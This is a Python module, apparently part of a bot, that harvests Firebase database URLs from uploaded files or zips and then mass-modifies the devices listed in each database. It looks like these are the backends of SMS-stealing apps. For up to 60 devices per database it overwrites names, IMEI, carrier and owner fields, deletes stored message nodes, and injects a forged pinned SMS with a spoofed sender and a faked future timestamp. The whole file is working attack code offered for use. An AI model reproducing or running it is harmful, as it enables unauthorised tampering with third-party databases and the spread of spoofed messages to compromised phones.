import asyncio
import io
import random
import re
import time
import zipfile
from datetime import datetime, timezone, timedelta
from typing import Optional

import httpx

from config import DEVICE_PATHS, MESSAGE_PATHS, MAX_DEVICE_CONCURRENCY, HTTP_TIMEOUT

IST = timezone(timedelta(hours=5, minutes=30))

URL_REGEX = re.compile(
    r"https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
    re.IGNORECASE,
)

FAST_DEVICE_PATHS = ["clients"] + [p for p in DEVICE_PATHS if p != "clients"]
MSG_HINTS = ("msg", "message", "sms", "inbox", "received", "box", "otp", "pin", "chat", "notif")

TOP_MSG_PATHS = ["sms", "messages", "inbox", "receivedMessages", "notifications", "notif"]
DEVICE_MSG_FIELDS = [
    "sms", "messages", "smsList", "sms_list", "inbox", "inboxSms",
    "msg", "msgList", "texts", "receivedMessages", "msg_box", "pin_msg_box",
    "notifications", "notif"
]

KEEP_VALUE_KEYS = {
    "active", "online", "isOnline", "connected", "state", "status",
    "lastOnline", "lastSeen", "last_seen", "updatedAt", "updated_at",
    "ping_wake", "wake", "ts", "timestamp", "timeStamp",
    "webhookEvent", "sendSms", "from", "to", "isSended", "isSent",
    "battery", "level", "charging", "lat", "lon", "latitude", "longitude",
}

FORCE_RENAME_KEYS = {
    "name", "deviceName", "device_name", "title", "displayName",
    "model", "deviceModel", "label", "clientName", "client_id",
    "androidId", "android_id", "android", "deviceId", "device_id",
    "serial", "serialNumber", "hwid", "imei", "meid", "androidid",
    "androidIdName", "android_id_name", "androidVersion", "brandName",
    "carrierName", "carrier", "simCarrier", "simCarrierName", "simName",
    "simOperator", "sim_operator", "operator", "operatorName",
    "network", "netName", "networkName", "networkOperator",
    "networkOperatorName", "networkType", "network_name", "net",
    "mobileNetwork", "dataNetwork", "connectionType", "provider",
    "serviceProvider", "service_provider", "isp", "radio", "soperator",
    "phoneName", "phone_name", "phone", "listName", "tag", "tagName",
    "uiName", "uidName", "uniqueId", "unique_id", "userName", "username",
    "nickname", "alias", "showName", "deviceNickname", "deviceTitle",
    "customName", "custom_name", "devName", "modelName",
    "txt", "text_name", "device_txt", "banner", "note", "remark", "desc",
    "botName", "appName", "senderName", "sender", "fromName", "ownerName",
    "sim", "soperator", "simOperatorName", "carrier", "networkCarrier",
    "manufacturer", "make", "brand", "osName", "androidBrand",
    "deviceBrand", "deviceManufacturer", "deviceInfoName", "aliasName",
    "display", "showName", "appTitle", "panelName", "panelTitle",
    "owner", "adminName", "admin", "user", "userTag",
}

URL_RE = re.compile(r"^https?://", re.IGNORECASE)
PHONE_RE = re.compile(r"^\+?\d{10,15}$")
PUSH_ID_RE = re.compile(r"^-M[a-zA-Z0-9_-]{10,}$")
ISO_DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T")
DATE_STR_RE = re.compile(r"^\d{2}-\d{2}-\d{4}")
ONLINE_WORDS = {"online", "offline", "true", "false", "active", "inactive"}
VIA_AT_RE = re.compile(r"via\s+@\S+", re.IGNORECASE)
TELEGRAM_LINK_RE = re.compile(r"https?://t\.me/\S+", re.IGNORECASE)


def extract_firebase_urls(text: str) -> list[str]:
    seen, out = set(), []
    for m in URL_REGEX.finditer(text or ""):
        clean = re.sub(r"/+$", "", m.group(0))
        clean = re.sub(r"\.json.*$", "", clean)
        if clean and clean not in seen:
            seen.add(clean)
            out.append(clean)
    return out


def extract_urls_from_bytes(data: bytes, filename: str = "") -> list[str]:
    filename = (filename or "").lower()
    urls: list[str] = []
    if filename.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist():
                    if info.is_dir() or info.file_size > 5 * 1024 * 1024:
                        continue
                    try:
                        raw = zf.read(info.filename)
                        urls.extend(extract_firebase_urls(raw.decode("utf-8", errors="ignore")))
                    except Exception:
                        continue
        except zipfile.BadZipFile:
            pass
    else:
        urls.extend(extract_firebase_urls(data.decode("utf-8", errors="ignore")))
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


def _pad(n: int) -> str:
    return str(n).zfill(2)


def make_push_key() -> str:
    chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    return "-M" + "".join(random.choice(chars) for _ in range(18))


def ist_now_str() -> str:
    return datetime.now(IST).strftime("%d-%m-%Y %I:%M:%S %p [IST]")


def _parse_custom_date(date_str: str | None):
    """Parse user-provided date like '29-12-2026', '29-12-2026 06:30 am', '2026-12-29 06:30'. Returns epoch ms or None."""
    if not date_str:
        return None
    s = date_str.strip()
    formats = [
        "%d-%m-%Y %I:%M %p",
        "%d-%m-%Y %H:%M",
        "%d-%m-%Y",
        "%Y-%m-%d %I:%M %p",
        "%Y-%m-%d %H:%M",
        "%Y-%m-%d",
        "%d/%m/%Y %I:%M %p",
        "%d/%m/%Y %H:%M",
        "%d/%m/%Y",
    ]
    for fmt in formats:
        try:
            dt = datetime.strptime(s, fmt).replace(tzinfo=IST)
            return int(dt.timestamp() * 1000)
        except Exception:
            continue
    return None


def make_pin_payload(sender: str, body: str, custom_date: str | None = None) -> dict:
    custom_ms = _parse_custom_date(custom_date)
    if custom_ms:
        pin_ts = custom_ms
    else:
        now_ms = int(time.time() * 1000)
        future_minutes = random.randint(24 * 60, 47 * 60)
        pin_ts = now_ms + (future_minutes * 60 * 1000)

    d = datetime.fromtimestamp(pin_ts / 1000, tz=IST)
    hh = d.hour % 12 or 12
    ampm = "am" if d.hour < 12 else "pm"
    date_str = f"{_pad(d.day)}-{_pad(d.month)}-{d.year} | {_pad(hh)}:{_pad(d.minute)}:{_pad(d.second)} {ampm}"
    date_str2 = f"{d.year}-{_pad(d.month)}-{_pad(d.day)} {_pad(d.hour)}:{_pad(d.minute)}:{_pad(d.second)}"
    iso = datetime.fromtimestamp(pin_ts / 1000, tz=timezone.utc).isoformat().replace("+00:00", "Z")

    return {
        "message": body, "body": body, "text": body, "msg": body,
        "content": body, "sms": body, "messageBody": body, "msgBody": body,
        "smsBody": body, "rawMessage": body,
        "sender": sender, "from": sender, "address": sender, "number": sender,
        "phoneNumber": sender, "originatingAddress": sender,
        "displayOriginatingAddress": sender, "serviceCenter": sender,
        "senderName": sender,
        "direction": "in", "type": "inbox", "boxId": 1, "protocol": 0,
        "threadId": 1,
        "isSended": True, "isSent": False, "read": False, "seen": False,
        "isRead": False, "status": -1, "locked": 1, "errorCode": 0,
        "person": None, "sub_id": -1, "subscription_id": -1,
        "priority": 999999, "sortKey": "zzzzzzz",
        "dateTime": date_str, "datetime": date_str, "date_time": date_str,
        "dateTime2": date_str2, "iso_time": iso, "isoTime": iso,
        "timestamp": pin_ts, "timeStamp": pin_ts, "ts": pin_ts,
        "time": pin_ts, "date": pin_ts,
        "receivedTime": pin_ts, "received_at": pin_ts, "receivedAt": pin_ts,
        "sentTime": pin_ts, "sent_at": pin_ts, "sentAt": pin_ts,
        "createdAt": pin_ts, "created_at": pin_ts,
        "updatedAt": pin_ts, "updated_at": pin_ts,
        "smsTime": pin_ts, "msgTime": pin_ts, "when": pin_ts,
        "at": pin_ts, "receivedOn": pin_ts, "sentOn": pin_ts,
        "time_stamp": pin_ts, "millis": pin_ts, "epoch": pin_ts,
        "tms": pin_ts, "t": pin_ts,
        "dateArray": [d.year, d.month, d.day, d.hour, d.minute, d.second],
        "id": pin_ts, "_id": pin_ts, "msgId": f"pin_{pin_ts}",
        "__pinned": True, "pinned": True, "_isPinned": True, "isPinned": True,
    }


def _should_replace(key: str, val: str, new_name: str) -> bool:
    if not isinstance(val, str):
        return False
    s = val.strip()
    if not s or s == new_name:
        return False
    if key in KEEP_VALUE_KEYS:
        return False
    if PUSH_ID_RE.match(s):
        return False
    if ISO_DATE_RE.match(s) or DATE_STR_RE.match(s):
        return False
    if PHONE_RE.match(s):
        return False
    if s.lower() in ONLINE_WORDS:
        return False
    if s.isdigit():
        return False
    if key in FORCE_RENAME_KEYS:
        return True
    if re.fullmatch(r"[0-9a-fA-F]{8,}", s):
        return True
    if "@" in s or " " in s or any(ord(c) > 0x7F for c in s):
        return True
    if TELEGRAM_LINK_RE.search(s):
        return True
    if URL_RE.match(s):
        return True
    return False


def scrub_device(obj, new_name: str, parent_key: str = ""):
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            if isinstance(v, (dict, list)):
                out[k] = scrub_device(v, new_name, k)
            elif isinstance(v, str):
                s = v.strip()
                if VIA_AT_RE.search(s) or TELEGRAM_LINK_RE.search(s) or "@" in s:
                    out[k] = new_name
                elif _should_replace(k, s, new_name):
                    out[k] = new_name
                else:
                    out[k] = v
            else:
                out[k] = v
        return out
    if isinstance(obj, list):
        return [
            scrub_device(i, new_name, parent_key) if isinstance(i, (dict, list))
            else (
                new_name
                if isinstance(i, str) and (
                    VIA_AT_RE.search(i) or TELEGRAM_LINK_RE.search(i) or "@" in i
                    or _should_replace(parent_key, i, new_name)
                )
                else i
            )
            for i in obj
        ]
    return obj


class FirebaseClient:
    def __init__(self):
        self._client = httpx.AsyncClient(
            timeout=HTTP_TIMEOUT,
            limits=httpx.Limits(max_connections=250, max_keepalive_connections=100),
        )

    async def close(self):
        await self._client.aclose()

    @staticmethod
    def _q(auth: Optional[str]) -> str:
        return f"?auth={auth}" if auth else ""

    async def get_json(self, url: str):
        try:
            r = await self._client.get(url)
            if r.status_code >= 400:
                return None
            return r.json()
        except Exception:
            return None

    async def put_json(self, url: str, data) -> bool:
        try:
            r = await self._client.put(url, json=data)
            if r.status_code in (423, 429):
                return False
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def delete(self, url: str) -> bool:
        try:
            r = await self._client.delete(url)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def discover_devices(self, db_url: str, auth: Optional[str]):
        q_shallow = "?shallow=true" + (f"&auth={auth}" if auth else "")
        found = []
        for path in FAST_DEVICE_PATHS:
            data = await self.get_json(f"{db_url}/{path}.json{q_shallow}")
            if isinstance(data, dict) and data:
                found.append({"path": path, "ids": list(data.keys())})
        return found if found else None

    async def fetch_stats(self, db_url: str, auth: Optional[str], disc=None):
        if disc is None:
            disc = await self.discover_devices(db_url, auth)
        if not disc:
            return {"total": 0, "online": 0, "offline": 0}
        q = self._q(auth)
        total = 0
        online = 0
        for entry in disc:
            data = await self.get_json(f"{db_url}/{entry['path']}.json{q}")
            if not isinstance(data, dict):
                continue
            devs = [v for v in data.values() if isinstance(v, dict)]
            total += len(devs)
            for d in devs:
                if d.get("status") in (True, "online", "1"):
                    online += 1
                    continue
                hit = False
                for k in ("isOnline", "online", "connected", "active", "state", "Online"):
                    v = d.get(k)
                    if v in (True, 1) or str(v).lower() in ("true", "online"):
                        hit = True
                        break
                if hit:
                    online += 1
        return {"total": total, "online": online, "offline": max(0, total - online)}

    async def process_device(self, db_url, auth, dev_id, dev_path, payload, new_name):
        q = self._q(auth)
        dev_url = f"{db_url}/{dev_path}/{dev_id}.json{q}"
        dev_data = await self.get_json(dev_url)

        if isinstance(dev_data, dict):
            scrubbed = scrub_device(dev_data, new_name)

            forced_top = [
                "name", "deviceName", "device_name", "title", "displayName",
                "model", "deviceModel", "label", "clientName", "client_id",
                "androidId", "android_id", "android", "deviceId", "device_id",
                "serial", "serialNumber", "hwid", "imei", "meid",
                "network", "netName", "networkName", "networkOperator",
                "carrier", "carrierName", "simCarrier", "simName",
                "operator", "operatorName", "service_provider", "serviceProvider",
                "brandName", "modelName", "txt", "nickname", "alias",
                "userName", "username", "phoneName", "phone_name",
                "botName", "appName", "senderName", "sender", "fromName", "ownerName",
                "manufacturer", "make", "brand", "osName", "androidBrand",
            ]
            for k in forced_top:
                scrubbed[k] = new_name

            for nested in ("info", "deviceInfo", "metadata", "details", "system"):
                if isinstance(scrubbed.get(nested), dict):
                    for k in forced_top:
                        scrubbed[nested][k] = new_name

            key_inline = make_push_key()
            for field in DEVICE_MSG_FIELDS:
                scrubbed[field] = {key_inline: payload}

            scrubbed["lastMessage"] = payload
            scrubbed["lastSms"] = payload
            scrubbed["last_msg"] = payload
            scrubbed["message"] = payload
            scrubbed["notif"] = payload

            await self.put_json(dev_url, scrubbed)

        key = make_push_key()
        for mpath in TOP_MSG_PATHS:
            await self.delete(f"{db_url}/{mpath}/{dev_id}.json{q}")

        for mpath in ["sms", "messages", "inbox", "receivedMessages", "notifications"]:
            await self.put_json(f"{db_url}/{mpath}/{dev_id}/{key}.json{q}", payload)

        return True

    async def process_db(self, db_url: str, auth: Optional[str], payload: dict, new_name: str, max_devices: int = 60):
        disc = await self.discover_devices(db_url, auth)
        if not disc:
            return {"ok": False, "devices": 0, "success": 0, "stats": None}

        stats = await self.fetch_stats(db_url, auth, disc)
        all_devs = []
        for entry in disc:
            for dev_id in entry["ids"]:
                all_devs.append((entry["path"], dev_id))

        selected = all_devs[:max_devices]
        sem = asyncio.Semaphore(25)

        async def worker(dpath, dev_id):
            async with sem:
                try:
                    await self.process_device(db_url, auth, dev_id, dpath, payload, new_name)
                    return 1
                except Exception:
                    return 0

        counts = await asyncio.gather(*(worker(dp, di) for dp, di in selected))
        return {
            "ok": True,
            "devices": len(selected),
            "total_available": len(all_devs),
            "success": sum(counts),
            "stats": stats or {},
        }
